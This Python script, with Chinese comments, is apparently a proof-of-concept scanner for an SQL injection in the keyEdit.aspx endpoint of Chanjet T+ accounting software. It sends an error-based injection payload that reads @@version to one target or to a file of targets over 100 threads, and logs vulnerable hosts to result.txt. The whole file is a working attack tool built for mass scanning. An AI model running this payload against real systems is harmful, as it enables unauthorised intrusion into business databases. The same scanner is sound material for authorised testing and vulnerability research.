import argparse,sys,requests,json
import urllib3
import warnings
from multiprocessing.dummy import Pool

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def main():
    # 单个url和一个文件
    # 初始化
    parse = argparse.ArgumentParser(description=" 畅捷通T+ keyEdit.aspx 存在SQL注入")

    # 添加命令行参数
    parse.add_argument('-u','--url',dest='url',type=str,help='please input your link')
    parse.add_argument('-f','--file',dest='file',type=str,help='please input your file')

    # 实例化
    args = parse.parse_args()

    # 对用户输入的参数做判断 输入正确 url file 输入错误弹出提示
    if args.url and not args.file:
        poc(args.url)
    elif args.file and not args.url:
        # 多线程处理
        url_list = [] # 用于接收读取文件之后的url
        with open(args.file,'r',encoding='utf-8') as fp:
            for url in fp.readlines():
                url_list.append(url.strip())
        mp = Pool(100)
        mp.map(poc,url_list)
        mp.close
        mp.join
        
    else:
        print(f"Usage python {sys.argv[0]} -h")

def poc(target):
    link = "/tplus/UFAQD/keyEdit.aspx?KeyID=1%27%20and%201=(select%20@@version)%20--&preload=1"
    headers = {
        "Upgrade-Insecure-Requests": "1",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.114 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "zh-CN,zh;q=0.9",
        "Connection": "close"
    }
    try:
        res1 = requests.get(url=target,headers=headers,verify=False,timeout=5)
        if res1.status_code == 200:
            res2 = requests.post(url=target+link,headers=headers,verify=False,timeout=5)
            if "Microsoft SQL Server" in res2.text and "在将 nvarchar 值" in res2.text:
                print(f"[+]该{target}存在sql注入")
                with open('result.txt','a',encoding='utf-8') as f:
                    f.write(f"[+]该{target}存在sql注入\n")
        else:
            print(f"[-]该{target}不存在sql注入")
    except:
        print(f"该{target}存在问题，请手工测试")
# 函数入口

if __name__ == "__main__":
    main()
